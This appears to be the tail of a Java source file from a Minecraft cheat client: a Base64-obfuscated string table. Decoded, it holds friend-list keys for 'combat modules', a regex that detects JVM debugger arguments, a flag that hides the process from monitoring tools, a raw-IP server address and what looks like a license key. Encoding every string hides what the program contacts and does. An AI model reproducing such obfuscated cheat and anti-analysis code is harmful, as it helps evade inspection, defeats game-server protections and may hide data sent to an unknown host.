         "c3luY0xvY2FsRnJpZW5kc1RvU2VydmVy",
         "bG9jYWxTdG9yYWdlLmdldEl0ZW0oJ3NraWRfZnJpZW5kcycp",
         "bG9jYWxTdG9yYWdlLnNldEl0ZW0oJ3NraWRfZnJpZW5kcyc=",
         "c2tpZF9mcmllbmRz",
         "cmVuZGVyRnJpZW5kc0xpc3Q=",
         "YWRkRnJpZW5kQWN0aW9u",
         "cmVtb3ZlRnJpZW5kQWN0aW9u",
         "b3BlbkZyaWVuZHNNb2RhbA==",
         "Y2xvc2VGcmllbmRzTW9kYWw=",
         "ZnJpZW5kc0xpc3RDb250YWluZXI=",
         "bmV3RnJpZW5kSW5wdXQ=",
         "ZnJpZW5kc01vZGFs",
         "ZnJpZW5kc0xpc3Q=",
         "RW50ZXIgYSB2YWxpZCBwbGF5ZXIgdXNlcm5hbWUgKDEtMTYgY2hhcnMpIQ==",
         "VGhpcyBwbGF5ZXIgaXMgYWxyZWFkeSBvbiB0aGUgbGlzdCE=",
         "Tm8gYWRkZWQgZnJpZW5kcy4=",
         "RW50ZXIgYSBwbGF5ZXIgbmFtZSBhYm92ZSB0byBpZ25vcmUgdGhlbSBpbiBjb21iYXQgbW9kdWxlcy4=",
         "bWMtaGVhZHMubmV0L2F2YXRhcg==",
         "ZnJpZW5kLWNhcmQ=",
         "ZnJpZW5kLWluZm8=",
         "ZnJpZW5kLWF2YXRhcg==",
         "c2tpZC13ZWJndWktd29ya2Vy",
         "KD9pKVxzKiI/LSg/OmFnZW50bGliOmpkd3B8WHJ1bmpkd3ApWzo9XVteXHMiXSsiP1xzKg==",
         "LVhYOi1Vc2VQZXJmRGF0YQ==",
         "aHR0cHM6Ly8zNy4xMTQuMzcuNjc=",
         "UldELU5RUVktR1M0Ni1aVFRE",
         "cndkJGRhbWFnZVRpbHQ="
      };
   }
}
